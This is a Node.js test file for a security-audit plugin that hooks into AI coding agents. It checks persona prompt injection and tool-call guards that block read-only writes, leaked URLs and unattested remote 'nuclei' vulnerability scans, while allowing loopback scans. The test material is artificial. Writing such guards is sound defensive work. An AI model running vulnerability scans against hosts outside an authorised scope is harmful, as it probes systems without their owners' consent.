'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { pathToFileURL } = require('url');
const { execFileSync, spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');

const activation = require('../hooks/activation');
const ensemble = require('../hooks/ensemble');
const guard = require('../hooks/guard');
const hookLib = require('../hooks/lib');
const peerBridge = require('../hooks/peer-bridge');
const promptHook = require('../hooks/prompt');
const sessionStart = require('../hooks/session-start');
const subagentStart = require('../hooks/subagent-start');
const cursorAdapter = require('../hooks/cursor-adapter');
const cursorSync = require('../scripts/cursor-sync');
const installAll = require('../scripts/install-all');
const { createAttestation } = require('../engine/dast-gate');

function mkTempDir(t, prefix) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  t.after(() => {
    try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* ignore */ }
  });
  return dir;
}

function mkWorkspace(t, prefix = 'tinfoil-ws-') {
  const ws = mkTempDir(t, prefix);
  fs.mkdirSync(path.join(ws, 'src'), { recursive: true });
  fs.writeFileSync(path.join(ws, 'src', 'app.js'), 'export const ok = true;\n');
  return ws;
}

function mkIsolatedEnv(t, overrides = {}) {
  const tmpHome = mkTempDir(t, 'tinfoil-iso-home-');
  const crewDir = path.join(tmpHome, '.config', 'crew');
  const stateDir = path.join(tmpHome, '.tinfoil-state');
  const xdgConfig = path.join(tmpHome, '.config');
  const base = {
    ...process.env,
    HOME: tmpHome,
    USERPROFILE: tmpHome,
    XDG_CONFIG_HOME: xdgConfig,
    CREW_CONFIG_DIR: crewDir,
    CREW_SESSION_STATE_DIR: path.join(crewDir, 'session-state'),
    TINFOIL_STATE_DIR: stateDir,
  };
  for (const k of [
    'TINFOIL_LEVEL',
    'TINFOIL_PERSONA',
    'TINFOIL_AUTO_ACTIVATE',
    'TINFOIL_SUBAGENTS',
    'TINFOIL_OUT_DIR',
    'CREW_ACTIVE_PERSONA',
    'CREW_SOLO_PERSONA',
    'CREW_EAGER_LOAD',
    'CREW_ENABLED',
    'CREW_ANTIGRAVITY_MODE',
    'CREW_GROK_MODE',
    'CLAUDE_CONFIG_DIR',
    'CODEX_HOME',
    'CURSOR_CONFIG_DIR',
    'PI_SESSION_ID',
    'OMP_SESSION_ID',
    'OPENCODE_SESSION_ID',
  ]) {
    delete base[k];
  }
  return { tmpHome, crewDir, stateDir, env: { ...base, ...overrides } };
}

function withProcessEnv(t, patch) {
  const prev = {};
  for (const k of Object.keys(patch)) {
    prev[k] = Object.prototype.hasOwnProperty.call(process.env, k) ? process.env[k] : undefined;
    if (patch[k] === undefined) delete process.env[k];
    else process.env[k] = patch[k];
  }
  t.after(() => {
    for (const [k, v] of Object.entries(prev)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  });
}

function writePopulatedPeerStores(ws) {
  fs.writeFileSync(path.join(ws, '.tinfoil.json'), JSON.stringify({
    schemaVersion: 1,
    persona: 'pete',
    posture: 'fail',
    counts: { critical: 1, high: 2, medium: 0, low: 0, dastVerified: 1 },
    findings: [],
  }));
  fs.writeFileSync(path.join(ws, '.neckbeard.json'), JSON.stringify({
    schemaVersion: 1,
    load: '100 req/s',
    boundaries: {
      external: { http: ['src/app.js'], webhook: ['src/hook.js'] },
      internal: { db: ['src/db.js'] },
    },
  }));
  fs.writeFileSync(path.join(ws, '.edgelord.json'), JSON.stringify({
    schemaVersion: 1,
    openBreaches: 3,
  }));
  fs.mkdirSync(path.join(ws, '.ai-audit'), { recursive: true });
  fs.writeFileSync(
    path.join(ws, '.ai-audit', 'annotations.jsonl'),
    [
      JSON.stringify({ file: 'src/app.js', risk_score: 0.85 }),
      JSON.stringify({ path: 'src/low.js', risk_score: 0.2 }),
      'not-json-line',
      JSON.stringify({ file: 'src/app.js', prism: { risk_score: 0.92 } }),
    ].join('\n') + '\n'
  );
  fs.mkdirSync(path.join(ws, '.security-audit'), { recursive: true });
  fs.writeFileSync(path.join(ws, '.security-audit', 'dast-scope.local.json'), JSON.stringify({
    schemaVersion: 1,
    allowedOrigins: ['https://staging.example.test'],
    mode: 'active-safe',
    maxRps: 5,
    maxDurationMinutes: 30,
    excludedPaths: ['/admin/delete'],
    owner: 'sec-lead',
    ticketRef: 'SEC-101',
    expiresAtUtc: new Date(Date.now() + 86400000).toISOString().replace(/\.\d{3}Z$/, 'Z'),
  }));
}

function runHookCli(scriptRel, stdinPayload, env, extraArgs = []) {
  const res = spawnSync(process.execPath, [path.join(ROOT, scriptRel), ...extraArgs], {
    input: typeof stdinPayload === 'string' ? stdinPayload : JSON.stringify(stdinPayload),
    encoding: 'utf8',
    env,
    timeout: 8000,
    shell: false,
  });
  return {
    status: res.status,
    stdout: String(res.stdout || ''),
    stderr: String(res.stderr || ''),
  };
}

// ============================================================================
// 1. OpenCode plugin (.opencode/plugins/tinfoil.mjs)
// ============================================================================
test('OpenCode plugin: ESM import, setup registration, commands, system injection, and read-only/DAST tool guard', async (t) => {
  const ws = mkWorkspace(t, 'tinfoil-oc-ws-');
  writePopulatedPeerStores(ws);
  const { env } = mkIsolatedEnv(t);
  const sid = 'oc-sess-1';
  withProcessEnv(t, {
    HOME: env.HOME,
    CREW_CONFIG_DIR: env.CREW_CONFIG_DIR,
    CREW_SESSION_STATE_DIR: env.CREW_SESSION_STATE_DIR,
    TINFOIL_STATE_DIR: env.TINFOIL_STATE_DIR,
    OPENCODE_SESSION_ID: sid,
    TINFOIL_LEVEL: undefined,
    TINFOIL_PERSONA: undefined,
    CREW_ENABLED: undefined,
    CREW_EAGER_LOAD: undefined,
    CREW_ACTIVE_PERSONA: undefined,
  });

  const modUrl = pathToFileURL(path.join(ROOT, '.opencode', 'plugins', 'tinfoil.mjs')).href;
  const mod = await import(modUrl);
  const plugin = mod.default;

  assert.equal(plugin.id, 'tinfoil');
  assert.equal(typeof plugin.setup, 'function');
  assert.equal(typeof plugin.server, 'function');

  // Bundled skills loaded
  const bundled = mod.loadBundledSkills();
  assert.ok(bundled.length >= 8, `expected >= 8 bundled skills, got ${bundled.length}`);
  assert.ok(bundled.some((s) => s.id === 'tinfoil-surface'));

  // Mock hostCtx for setup()
  const addedSkills = [];
  const commands = new Map();
  const sessionHooks = new Map();
  const toolHooks = new Map();
  const hostCtx = {
    skill: { transform: async (fn) => fn({ add: (s) => addedSkills.push(s) }) },
    command: { transform: async (fn) => fn({ add: (c) => commands.set(c.name, c) }) },
    session: { hook: async (name, fn) => sessionHooks.set(name, fn) },
    tool: { hook: async (name, fn) => toolHooks.set(name, fn) },
  };
  await plugin.setup(hostCtx);

  assert.equal(addedSkills.length, bundled.length);
  assert.ok(commands.has('tinfoil'));
  assert.ok(commands.has('tinfoil-surface'));
  assert.ok(commands.has('tinfoil-memory'));
  assert.ok(sessionHooks.has('context'));
  assert.ok(sessionHooks.has('compaction'));
  assert.ok(toolHooks.has('before'));

  // Server hooks
  const srv = await plugin.server();
  const cfg = {};
  await srv.config(cfg);
  assert.equal(cfg.skills.paths.length, 1);
  // Idempotent config
  await srv.config(cfg);
  assert.equal(cfg.skills.paths.length, 1);

  // Standby: system prompt untouched and tool calls allowed
  const standbyEvt = { cwd: ws, session_id: sid, system: [] };
  sessionHooks.get('context')(standbyEvt);
  assert.equal(standbyEvt.system.length, 0);
  await srv['tool.execute.before']({ tool: 'write', sessionID: sid, cwd: ws }, { args: { filePath: 'src/app.js', content: 'ok' } });

  // Enable via command + alter-ego petra
  const enableMsg = await commands.get('tinfoil').execute({ prompt: { text: 'paranoid' }, session_id: sid, cwd: ws });
  assert.match(enableMsg, /paranoid/);
  const egoMsg = await commands.get('tinfoil').execute({ prompt: 'petra', session_id: sid, cwd: ws });
  assert.match(egoMsg, /Paranoid Petra/);

  // Status command reflects level + alter-ego + peer store
  const statusMsg = await commands.get('tinfoil').execute({ prompt: { text: 'status' }, session_id: sid, cwd: ws });
  assert.match(statusMsg, /Paranoid Petra/);
  assert.match(statusMsg, /level=paranoid/);
  assert.match(statusMsg, /posture=fail/);

  // Session context & compaction hooks inject TinFoil rules + peer context
  const ctxEvt = { cwd: ws, session_id: sid, system: [] };
  sessionHooks.get('context')(ctxEvt);
  assert.equal(ctxEvt.system.length, 1);
  assert.match(ctxEvt.system[0].text, /Paranoid Petra/);
  assert.match(ctxEvt.system[0].text, /level: paranoid/);
  assert.match(ctxEvt.system[0].text, /Self\(\.tinfoil\.json\)/);

  // Server experimental.chat.system.transform appends both to empty and populated system arrays
  const resEmpty = { system: [] };
  await srv['experimental.chat.system.transform']({ sessionID: sid, cwd: ws }, resEmpty);
  assert.equal(resEmpty.system.length, 1);
  assert.match(resEmpty.system[0], /Paranoid Petra/);

  const resPopulated = { system: ['Base prompt'] };
  await srv['experimental.chat.system.transform']({ sessionID: sid, cwd: ws }, resPopulated);
  assert.equal(resPopulated.system.length, 1);
  assert.match(resPopulated.system[0], /^Base prompt\n\n/);

  // Server tool.execute.before blocks read-only source writes (camelCase filePath + lowercase tool)
  await assert.rejects(
    () => srv['tool.execute.before']({ tool: 'write', sessionID: sid, cwd: ws }, { args: { filePath: 'src/app.js', content: 'evil' } }),
    /read-only/i
  );
  // hostCtx tool.hook('before') also blocks sibling store mutation
  assert.throws(
    () => toolHooks.get('before')({ tool: 'edit', session_id: sid, cwd: ws, args: { filePath: '.neckbeard.json', newString: '{}' } }),
    /sibling/i
  );
  // Blocks uncensored .tinfoil.json
  await assert.rejects(
    () => srv['tool.execute.before']({ tool: 'write', sessionID: sid, cwd: ws }, { args: { filePath: '.tinfoil.json', content: '{"url":"https://leak.example.com"}' } }),
    /censorship/i
  );
  // Blocks unattested remote DAST command
  await assert.rejects(
    () => srv['tool.execute.before']({ tool: 'bash', sessionID: sid, cwd: ws }, { args: { command: 'nuclei -u https://staging.example.test/api' } }),
    /DAST Scope Lock/i
  );
  // Allows clean deliverables + loopback DAST
  await srv['tool.execute.before']({ tool: 'write', sessionID: sid, cwd: ws }, { args: { filePath: 'security-audit/findings.sarif', content: '{}' } });
  await srv['tool.execute.before']({ tool: 'bash', sessionID: sid, cwd: ws }, { args: { command: 'nuclei -u http://127.0.0.1:3000' } });

  // Sub-skill command activates one-shot, preserves active paranoid level, and session.idle clears one-shot
  const surfaceOut = await commands.get('tinfoil-surface').execute({ args: 'src/', session_id: sid, cwd: ws });
  assert.match(surfaceOut, /level: paranoid/);

  const osSid = 'oc-oneshot-1';
  const osOut = await commands.get('tinfoil-audit').execute({ args: 'src/', session_id: osSid, cwd: ws });
  assert.match(osOut, /TINFOIL MODE ACTIVE/);
  assert.equal(activation.readPersonaSessionState('tinfoil', osSid, process.env).oneShot, true);
  await srv.event({ event: { type: 'session.idle', properties: { sessionID: osSid } } });
  assert.equal(activation.readPersonaSessionState('tinfoil', osSid, process.env).oneShot, false);
  assert.equal(mod.assembleContextPayload(ws, osSid, process.env), '', 'one-shot must not permanently stick active after session.idle');

  // /tinfoil off MUST disable even when TINFOIL_LEVEL=full is set in env
  process.env.TINFOIL_LEVEL = 'full';
  const offMsg = await commands.get('tinfoil').execute({ prompt: { text: 'off' }, session_id: sid, cwd: ws });
  assert.match(offMsg, /Standby/i);
  assert.equal(mod.assembleContextPayload(ws, sid, process.env), '');
  // Now writes are permitted again because session explicitly turned off
  await srv['tool.execute.before']({ tool: 'write', sessionID: sid, cwd: ws }, { args: { filePath: 'src/app.js', content: 'ok' } });

  // /crew on and /crew off via handleOpenCodeCommand
  assert.equal(mod.handleOpenCodeCommand('/crew on', { sessionId: 'oc-crew', cwd: ws, env }), '');
  assert.equal(activation.readCrewSessionState('oc-crew', env).enabled, true);
  assert.equal(mod.handleOpenCodeCommand('/crew off', { sessionId: 'oc-crew', cwd: ws, env }), '');
  assert.equal(activation.readCrewSessionState('oc-crew', env).enabled, false);
});

// ============================================================================
// 2. Pi / Oh My Pi extension (pi-extension/index.js)
// ============================================================================
test('Pi extension: parseTinfoilPiCommand, registerCommand, lifecycle hooks, skill commands, and tool_call guard', async (t) => {
  const ws = mkWorkspace(t, 'tinfoil-pi-ws-');
  writePopulatedPeerStores(ws);
  const { env } = mkIsolatedEnv(t);
  const sid = 'pi-sess-1';
  withProcessEnv(t, {
    HOME: env.HOME,
    CREW_CONFIG_DIR: env.CREW_CONFIG_DIR,
    CREW_SESSION_STATE_DIR: env.CREW_SESSION_STATE_DIR,
    TINFOIL_STATE_DIR: env.TINFOIL_STATE_DIR,
    PI_SESSION_ID: sid,
    TINFOIL_LEVEL: undefined,
    TINFOIL_PERSONA: undefined,
    CREW_ENABLED: undefined,
    CREW_EAGER_LOAD: undefined,
    CREW_ACTIVE_PERSONA: undefined,
  });

  const modUrl = pathToFileURL(path.join(ROOT, 'pi-extension', 'index.js')).href;
  const { default: registerTinfoilPi, parseTinfoilPiCommand } = await import(modUrl);

  // Unit tests for parseTinfoilPiCommand
  assert.deepEqual(parseTinfoilPiCommand('', 'off'), { type: 'set-level', level: 'full' });
  assert.deepEqual(parseTinfoilPiCommand('', 'full'), { type: 'status' });
  assert.deepEqual(parseTinfoilPiCommand('status', 'off'), { type: 'status' });
  assert.deepEqual(parseTinfoilPiCommand('on', 'off'), { type: 'set-level', level: 'full' });
  assert.deepEqual(parseTinfoilPiCommand('disable', 'full'), { type: 'set-level', level: 'off' });
  assert.deepEqual(parseTinfoilPiCommand('ultra', 'off'), { type: 'set-level', level: 'paranoid' });
  assert.deepEqual(parseTinfoilPiCommand('petra', 'full'), { type: 'alter-ego', persona: 'petra' });
  assert.deepEqual(parseTinfoilPiCommand('bogus-arg', 'full'), { type: 'invalid' });

  // Mock Pi host API
  const commands = new Map();
  const events = new Map();
  const sentMessages = [];
  const host = {
    registerCommand(name, spec) { commands.set(name, spec); },
    on(eventName, handler) { events.set(eventName, handler); },
    sendUserMessage(prompt, opts) { sentMessages.push({ prompt, opts }); },
  };
  registerTinfoilPi(host);

  assert.ok(commands.has('tinfoil'));
  for (const sk of ['tinfoil-audit', 'tinfoil-surface', 'tinfoil-dast', 'tinfoil-ingest', 'tinfoil-reverify', 'tinfoil-report', 'tinfoil-memory']) {
    assert.ok(commands.has(sk), `missing Pi skill command ${sk}`);
  }
  assert.ok(events.has('session_start'));
  assert.ok(events.has('agent_start'));
  assert.ok(events.has('agent_end'));
  assert.ok(events.has('before_agent_start'));
  assert.ok(events.has('tool_call'));

  // Completions
  const comps = commands.get('tinfoil').getArgumentCompletions('p');
  assert.deepEqual(comps.map((c) => c.value), ['paranoid', 'pete', 'petra']);

  // Mock ctx
  const statuses = [];
  const notifications = [];
  let idle = true;
  const ctx = {
    cwd: ws,
    sessionId: sid,
    isIdle: () => idle,
    ui: {
      theme: { fg: (tone, text) => `[${tone}:${text}]` },
      setStatus: (key, val) => statuses.push({ key, val }),
      notify: (msg, kind) => notifications.push({ msg, kind }),
    },
  };

  // Standby session_start clears status & tool_call allows
  await events.get('session_start')({}, ctx);
  assert.equal(statuses[statuses.length - 1].val, undefined);
  assert.equal(await events.get('tool_call')({ toolName: 'write', input: { path: 'src/app.js', content: 'x' }, cwd: ws }, ctx), undefined);

  // Standby before_agent_start deletes sections.tinfoil
  const standbyPromptEvt = { systemPromptOptions: { sections: { tinfoil: 'stale' } }, cwd: ws };
  await events.get('before_agent_start')(standbyPromptEvt, ctx);
  assert.equal('tinfoil' in standbyPromptEvt.systemPromptOptions.sections, false);

  // /tinfoil paranoid & /tinfoil petra & /tinfoil status & invalid warning
  await commands.get('tinfoil').handler('paranoid', ctx);
  assert.match(statuses[statuses.length - 1].val, /PARANOID/);
  assert.match(statuses[statuses.length - 1].val, /posture:fail/);

  await commands.get('tinfoil').handler('petra', ctx);
  assert.match(statuses[statuses.length - 1].val, /Petra/);

  await commands.get('tinfoil').handler('status', ctx);
  assert.match(notifications[notifications.length - 1].msg, /TinFoil \[paranoid\] \(petra\)/);

  await commands.get('tinfoil').handler('nonsense', ctx);
  assert.equal(notifications[notifications.length - 1].kind, 'warning');

  // before_agent_start across all 3 systemPrompt formats
  const evtSections = { systemPromptOptions: { sections: {} }, cwd: ws };
  await events.get('before_agent_start')(evtSections, ctx);
  assert.match(evtSections.systemPromptOptions.sections.tinfoil, /Paranoid Petra/);

  const evtArray = { systemPrompt: ['Base'], cwd: ws };
  const resArray = await events.get('before_agent_start')(evtArray, ctx);
  assert.equal(resArray.systemPrompt.length, 2);
  assert.match(resArray.systemPrompt[1], /level: paranoid/);

  const evtStr = { systemPrompt: 'Intro', cwd: ws };
  const resStr = await events.get('before_agent_start')(evtStr, ctx);
  assert.match(resStr.systemPrompt, /^Intro\n\n/);

  // agent_start busy indicator + throwing theme.fg resilience
  const brokenThemeCtx = {
    ...ctx,
    ui: { ...ctx.ui, theme: { fg: () => { throw new Error('theme fail'); } } },
  };
  await events.get('agent_start')({}, brokenThemeCtx);
  assert.match(statuses[statuses.length - 1].val, /●/);

  // tool_call blocks read-only source write, sibling store, uncensored .tinfoil.json, and unattested remote DAST
  const blockedSrc = await events.get('tool_call')({ toolName: 'write', input: { path: 'src/app.js', content: 'hack' }, cwd: ws }, ctx);
  assert.equal(blockedSrc.block, true);
  assert.match(blockedSrc.reason, /read-only/i);
  assert.match(statuses[statuses.length - 1].val, /1 fenced/);

  const blockedRemote = await events.get('tool_call')({ toolName: 'bash', input: { command: 'nuclei -u https://staging.example.test/api' }, cwd: ws }, ctx);
  assert.equal(blockedRemote.block, true);
  assert.match(blockedRemote.reason, /DAST Scope Lock/i);

  // tool_call allows clean deliverable & loopback DAST
  assert.equal(await events.get('tool_call')({ toolName: 'write', input: { path: 'security-audit/findings.sarif', content: '{}' }, cwd: ws }, ctx), undefined);
  assert.equal(await events.get('tool_call')({ toolName: 'bash', input: { command: 'nuclei -u http://127.0.0.1:8080' }, cwd: ws }, ctx), undefined);

  // Create attestation -> remote DAST now allowed via Pi tool_call!
  createAttestation({ repoRoot: ws, humanConfirmed: true });
  assert.equal(await events.get('tool_call')({ toolName: 'bash', input: { command: 'nuclei -u https://staging.example.test/api' }, cwd: ws }, ctx), undefined);

  // /tinfoil off -> back to standby
  await commands.get('tinfoil').handler('off', ctx);
  assert.equal(statuses[statuses.length - 1].val, undefined);

  // /tinfoil-surface activates one-shot from standby; busy uses deliverAs: 'followUp'
  idle = false;
  commands.get('tinfoil-surface').handler('src/api', ctx);
  assert.equal(sentMessages[sentMessages.length - 1].prompt, '/skill:tinfoil-surface src/api');
  assert.equal(sentMessages[sentMessages.length - 1].opts.deliverAs, 'followUp');
  assert.equal(activation.readPersonaSessionState('tinfoil', sid, process.env).oneShot, true);

  // agent_end clears one-shot -> back to off
  await events.get('agent_end')({}, ctx);
  assert.equal(activation.readPersonaSessionState('tinfoil', sid, process.env).oneShot, false);
  assert.equal(statuses[statuses.length - 1].val, undefined);

  // Idle skill command without args omits deliverAs
  idle = true;
  commands.get('tinfoil-audit').handler('', ctx);
  assert.equal(sentMessages[sentMessages.length - 1].prompt, '/skill:tinfoil-audit');
  assert.equal('deliverAs' in sentMessages[sentMessages.length - 1].opts, false);
});

// ============================================================================
// 3. hooks/subagent-start.js
// ============================================================================
test('subagent-start.js handles standby, active, off, utility/sibling filtering, self-targeting, alter-ego, and CLI execution', (t) => {
  const ws = mkWorkspace(t, 'tinfoil-sub-ws-');
  writePopulatedPeerStores(ws);
  const { env } = mkIsolatedEnv(t);

  // Standby + generic subagent -> empty
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-1', cwd: ws }, env), '');

  // Standby + self-targeting subagent (tinfoil-auditor) -> hydrates full context
  const selfOut = subagentStart.buildSubagentContext({ session_id: 'sub-1', cwd: ws, agent_type: 'tinfoil-auditor' }, env);
  assert.match(selfOut, /TINFOIL MODE ACTIVE \(Paranoid Pete\), level: full/);
  assert.match(selfOut, /Self\(\.tinfoil\.json\)/);

  // Utility & sibling subagents -> always skipped even when active
  const activeEnv = { ...env, TINFOIL_LEVEL: 'paranoid', TINFOIL_PERSONA: 'petra' };
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-2', cwd: ws, agent_type: 'Explore' }, activeEnv), '');
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-2', cwd: ws, agent_type: 'neckbeard' }, activeEnv), '');
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-2', cwd: ws, agent_type: 'edgelord-fuzzer' }, activeEnv), '');

  // Active mode + generic subagent in multi-peer workspace (because .neckbeard.json & .edgelord.json exist) -> skipped unless eager
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-2', cwd: ws, agent_type: 'custom-worker' }, activeEnv), '');
  const eagerOut = subagentStart.buildSubagentContext(
    { session_id: 'sub-2', cwd: ws, agent_type: 'custom-worker' },
    { ...activeEnv, CREW_EAGER_LOAD: '1' }
  );
  assert.match(eagerOut, /Paranoid Petra/);
  assert.match(eagerOut, /level: paranoid/);

  // Active solo workspace + generic subagent -> injects
  const soloWs = mkWorkspace(t, 'tinfoil-sub-solo-');
  const soloOut = subagentStart.buildSubagentContext({ session_id: 'sub-3', cwd: soloWs }, activeEnv);
  assert.match(soloOut, /Paranoid Petra/);

  // Explicit /tinfoil off -> suppressed even for tinfoil-auditor
  promptHook.handlePromptEvent({ session_id: 'sub-off', cwd: ws, prompt: '/tinfoil off' }, env);
  assert.equal(subagentStart.buildSubagentContext({ session_id: 'sub-off', cwd: ws, agent_type: 'tinfoil-auditor' }, env), '');

  // TINFOIL_SUBAGENTS=0 -> suppressed
  assert.equal(
    subagentStart.buildSubagentContext({ session_id: 'sub-3', cwd: soloWs, agent_type: 'tinfoil-auditor' }, { ...activeEnv, TINFOIL_SUBAGENTS: '0' }),
    ''
  );

  // CLI subprocess invocation emits valid SubagentStart JSON envelope
  const cliRes = runHookCli('hooks/subagent-start.js', { session_id: 'sub-cli', cwd: soloWs, agent_type: 'tinfoil-auditor' }, activeEnv);
  assert.equal(cliRes.status, 0);
  const parsed = JSON.parse(cliRes.stdout);
  assert.equal(parsed.hookSpecificOutput.hookEventName, 'SubagentStart');
  assert.match(parsed.hookSpecificOutput.additionalContext, /Paranoid Petra/);
});

// ============================================================================
// 4. hooks/session-start.js
// ============================================================================
test('session-start.js handles standby, populated peer summary, Crew ensemble mode, degraded peers, levels/alter-egos, and token budget', (t) => {
  const soloWs = mkWorkspace(t, 'tinfoil-ss-solo-');
  const { env } = mkIsolatedEnv(t);

  // 1. Standby -> 0 bytes
  assert.equal(sessionStart.handleSessionStart({ session_id: 'ss-1', cwd: soloWs }, env), '');
  const standbyCli = runHookCli('hooks/session-start.js', { session_id: 'ss-1', cwd: soloWs }, env);
  assert.equal(standbyCli.status, 0);
  assert.equal(standbyCli.stdout, '');

  // 2. Solo empty token budget <= 1,100 across lite, full, paranoid
  for (const lvl of ['lite', 'full', 'paranoid']) {
    const out = sessionStart.handleSessionStart({ session_id: `ss-${lvl}`, cwd: soloWs }, { ...env, TINFOIL_LEVEL: lvl });
    assert.match(out, new RegExp(`level: ${lvl}`));
    assert.ok(hookLib.estimateTokens(out) <= 1100, `solo empty budget exceeded for ${lvl}: ${hookLib.estimateTokens(out)}`);
  }

  // 3. Explicit off returns empty from both handleSessionStart and buildFullTinfoilContext
  promptHook.handlePromptEvent({ session_id: 'ss-off', cwd: soloWs, prompt: '/tinfoil off' }, env);
  assert.equal(sessionStart.handleSessionStart({ session_id: 'ss-off', cwd: soloWs }, env), '');
  assert.equal(sessionStart.buildFullTinfoilContext({ session_id: 'ss-off', cwd: soloWs }, env), '');

  // 4. Populated workspace with .tinfoil.json, .neckbeard.json, .edgelord.json, .ai-audit/, dast-scope
  const popWs = mkWorkspace(t, 'tinfoil-ss-pop-');
  writePopulatedPeerStores(popWs);
  promptHook.handlePromptEvent({ session_id: 'ss-pop', cwd: popWs, prompt: '/tinfoil petra' }, env);
  promptHook.handlePromptEvent({ session_id: 'ss-pop', cwd: popWs, prompt: '/tinfoil paranoid' }, env);
  const popCtx = sessionStart.handleSessionStart({ session_id: 'ss-pop', cwd: popWs }, env);
  assert.match(popCtx, /Paranoid Petra/);
  assert.match(popCtx, /level: paranoid/);
  assert.match(popCtx, /Crew Ensemble Active/);
  assert.match(popCtx, /Self\(\.tinfoil\.json\): posture=fail \(1C\/2H, 1 DAST-verified\)/);
  assert.match(popCtx, /NeckBeard\(\.neckbeard\.json\): 2 ext \/ 1 int boundaries, load=100 req\/s/);
  assert.match(popCtx, /EdgeLord: 3 open breach\(es\)/);
  assert.match(popCtx, /VIBES PRISM: 1 high-risk file\(s\) >= 0\.60/);
  assert.match(popCtx, /DAST scope: local config present/);

  // 5. Crew ensemble mode: solo TinFoil emits Crew roster banner; multi-peer with higher-priority NeckBeard defers (empty)
  const crewSolo = sessionStart.handleSessionStart({ session_id: 'ss-crew-solo', cwd: soloWs }, { ...env, CREW_ENABLED: '1' });
  assert.match(crewSolo, /Crew active \[level=full\]/);
  const crewMulti = sessionStart.handleSessionStart({ session_id: 'ss-crew-multi', cwd: popWs }, { ...env, CREW_ENABLED: '1' });
  assert.equal(crewMulti, '', 'non-leader TinFoil should defer Crew banner when higher-priority peer exists');

  // 6. Degraded / corrupt peer stores never crash SessionStart
  const badWs = mkWorkspace(t, 'tinfoil-ss-bad-');
  fs.writeFileSync(path.join(badWs, '.tinfoil.json'), '{not-valid-json');
  fs.writeFileSync(path.join(badWs, '.neckbeard.json'), '{"boundaries":{"external":"oops","internal":null},"load":{"nested":1}}');
  fs.writeFileSync(path.join(badWs, '.edgelord.json'), '[]');
  fs.mkdirSync(path.join(badWs, '.ai-audit'), { recursive: true });
  fs.writeFileSync(path.join(badWs, '.ai-audit', 'annotations.jsonl'), '{corrupt\n{"file":123,"risk_score":0.9}\n');
  const badOut = sessionStart.handleSessionStart({ session_id: 'ss-bad', cwd: badWs }, { ...env, TINFOIL_LEVEL: 'lite' });
  assert.match(badOut, /TINFOIL MODE ACTIVE/);
  assert.match(badOut, /0 ext \/ 0 int boundaries/);

  // 7. CLI subprocess emits SessionStart JSON envelope
  const cliRes = runHookCli('hooks/session-start.js', { session_id: 'ss-cli', cwd: soloWs }, { ...env, TINFOIL_LEVEL: 'full', TINFOIL_PERSONA: 'petra' });
  assert.equal(cliRes.status, 0);
  const parsed = JSON.parse(cliRes.stdout);
  assert.equal(parsed.hookSpecificOutput.hookEventName, 'SessionStart');
  assert.match(parsed.hookSpecificOutput.additionalContext, /Paranoid Petra/);
});

// ============================================================================
// 5. hooks/cursor-adapter.js
// ============================================================================
test('cursor-adapter.js covers all events, deny/allow envelopes, tool mappings, and fail-closed malformed stdin', (t) => {
  const ws = mkWorkspace(t, 'tinfoil-cur-ws-');
  const { env } = mkIsolatedEnv(t);
  const activeEnv = { ...env, TINFOIL_LEVEL: 'full' };

  // Tool name mapping
  assert.equal(cursorAdapter.mapCursorToolName('Shell'), 'Bash');
  assert.equal(cursorAdapter.mapCursorToolName('run_terminal_cmd'), 'Bash');
  assert.equal(cursorAdapter.mapCursorToolName('StrReplace'), 'Edit');
  assert.equal(cursorAdapter.mapCursorToolName('search_replace'), 'Edit');
  assert.equal(cursorAdapter.mapCursorToolName('create_file'), 'Write');
  assert.equal(cursorAdapter.mapCursorToolName('multi_edit'), 'MultiEdit');
  assert.equal(cursorAdapter.mapCursorToolName('patch_file'), 'apply_patch');
  assert.equal(cursorAdapter.mapCursorToolName('notebook_edit'), 'NotebookEdit');
  assert.equal(cursorAdapter.mapCursorToolName(''), 'Unknown');

  // normalizeCursorPayload workspace_roots fallback & camelCase fields
  const normEdit = cursorAdapter.normalizeCursorPayload('preToolUse', {
    conversation_id: 'conv-1',
    workspace_roots: [ws],
    tool: 'StrReplace',
    filePath: 'src/app.js',
    newString: 'bad',
  });
  assert.equal(normEdit.session_id, 'conv-1');
  assert.equal(normEdit.cwd, ws);
  assert.equal(normEdit.tool_name, 'Edit');
  assert.equal(normEdit.tool_input.file_path, 'src/app.js');
  assert.equal(normEdit.tool_input.new_string, 'bad');

  // sessionStart (standby vs active)
  const ssStandby = cursorAdapter.runCursorEvent('sessionStart', { session_id: 'c1', cwd: ws }, env);
  assert.equal(ssStandby.exitCode, 0);
  assert.deepEqual(ssStandby.output, {});

  const ssActive = cursorAdapter.runCursorEvent('sessionStart', { session_id: 'c2', cwd: ws }, activeEnv);
  assert.equal(ssActive.exitCode, 0);
  assert.match(ssActive.output.additional_context, /TINFOIL MODE ACTIVE/);

  // subagentStart
  const subAllow = cursorAdapter.runCursorEvent('subagentStart', { session_id: 'c3', cwd: ws, agent_type: 'tinfoil-auditor' }, env);
  assert.equal(subAllow.exitCode, 0);
  assert.equal(subAllow.output.permission, 'allow');
  assert.match(subAllow.output.additional_context, /TINFOIL MODE ACTIVE/);

  // beforeSubmitPrompt
  const pStandby = cursorAdapter.runCursorEvent('beforeSubmitPrompt', { session_id: 'c4', cwd: ws, prompt: 'hello' }, env);
  assert.equal(pStandby.exitCode, 0);
  assert.deepEqual(pStandby.output, { continue: true });

  const pSkill = cursorAdapter.runCursorEvent('beforeSubmitPrompt', { session_id: 'c4', cwd: ws, prompt: '/tinfoil-surface src/' }, env);
  assert.equal(pSkill.exitCode, 0);
  assert.equal(pSkill.output.continue, true);
  assert.match(pSkill.output.additional_context, /skills\/tinfoil-surface\/SKILL\.md/);

  // beforeShellExecution: denies remote DAST & sed -i, allows loopback & read-only commands
  const shDenyDast = cursorAdapter.runCursorEvent('beforeShellExecution', { session_id: 'c5', cwd: ws, command: 'nuclei -u https://remote.example.test' }, activeEnv);
  assert.equal(shDenyDast.exitCode, 2);
  assert.equal(shDenyDast.output.permission, 'deny');
  assert.match(shDenyDast.output.agentMessage, /DAST Scope Lock/i);
  assert.equal(shDenyDast.output.userMessage, shDenyDast.output.agentMessage);

